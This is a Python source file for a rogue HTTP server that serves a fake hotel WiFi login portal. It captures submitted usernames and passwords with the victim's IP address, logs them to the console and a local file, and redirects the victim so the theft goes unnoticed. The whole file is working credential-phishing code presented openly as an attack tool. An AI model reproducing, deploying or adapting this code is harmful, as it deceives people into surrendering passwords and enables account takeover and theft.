"""
fake_server.py - Rogue HTTP server that captures login credentials.

Serves a fake "Hotel WiFi Portal" login page and logs any credentials
submitted via POST /login to the console and to a file.
"""

import argparse
import os
import sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse

CREDENTIALS_FILE = os.path.join(os.path.dirname(__file__), "captured_credentials.txt")
LOGIN_HTML_PATH  = os.path.join(os.path.dirname(__file__), "login.html")

ERROR_PAGE = b"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Error</title></head>
<body style="font-family:sans-serif;text-align:center;padding:60px">
  <h2>Credenciales incorrectas</h2>
  <p>Por favor, vuelve a intentarlo o contacta con recepci\xc3\xb3n.</p>
  <a href="/">Volver</a>
</body></html>"""


class CredentialHandler(BaseHTTPRequestHandler):
    """HTTP request handler that serves the fake portal and intercepts POSTs."""

    # ------------------------------------------------------------------
    # Logging
    # ------------------------------------------------------------------

    def log_message(self, fmt, *args):
        """Override to add timestamps to every request log line."""
        ts = datetime.now().strftime("%H:%M:%S")
        sys.stdout.write(f"[{ts}] {self.address_string()} - {fmt % args}\n")
        sys.stdout.flush()

    # ------------------------------------------------------------------
    # GET /  →  serve login.html
    # ------------------------------------------------------------------

    def do_GET(self):
        """Serve login.html for any GET request."""
        try:
            with open(LOGIN_HTML_PATH, "rb") as f:
                body = f.read()
            self._send(200, "text/html; charset=utf-8", body)
        except FileNotFoundError:
            self._send(404, "text/plain", b"login.html not found")

    # ------------------------------------------------------------------
    # POST /login  →  extract credentials
    # ------------------------------------------------------------------

    def do_POST(self):
        """Parse submitted form data and capture username / password."""
        if urlparse(self.path).path != "/login":
            self._send(404, "text/plain", b"Not found")
            return

        length = int(self.headers.get("Content-Length", 0))
        body   = self.rfile.read(length).decode("utf-8", errors="replace")
        params = parse_qs(body)

        username = params.get("username", [""])[0]
        password = params.get("password", [""])[0]

        self._log_credentials(username, password)

        # Redirect back to a generic error page to avoid suspicion
        self.send_response(302)
        self.send_header("Location", "/")
        self.end_headers()

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _send(self, code: int, content_type: str, body: bytes) -> None:
        """Send a simple HTTP response."""
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _log_credentials(self, username: str, password: str) -> None:
        """Print captured credentials to stdout and append to file."""
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        src_ip = self.client_address[0]

        line = (
            f"[CREDENCIAL CAPTURADA] "
            f"Desde: {src_ip} | "
            f"Usuario: {username} | "
            f"Contraseña: {password} | "
            f"Timestamp: {ts}"
        )
        print("\n" + "=" * 70)
        print(line)
        print("=" * 70 + "\n")
        sys.stdout.flush()

        with open(CREDENTIALS_FILE, "a", encoding="utf-8") as f:
            f.write(line + "\n")


# ---------------------------------------------------------------------------
# CLI entry point
# ---------------------------------------------------------------------------

def run_server(host: str, port: int) -> None:
    """Start the HTTP server and block until Ctrl+C."""
    server = HTTPServer((host, port), CredentialHandler)
    print(f"[*] Fake HTTP server listening on {host}:{port}")
    print(f"[*] Credentials will be saved to: {CREDENTIALS_FILE}")
    print("[*] Press Ctrl+C to stop.\n")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] Server stopped.")
    finally:
        server.server_close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Rogue HTTP server – captures credentials from the fake login portal."
    )
    parser.add_argument("--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--port", default=8080, type=int, help="TCP port (default: 8080)")
    args = parser.parse_args()

    run_server(args.host, args.port)
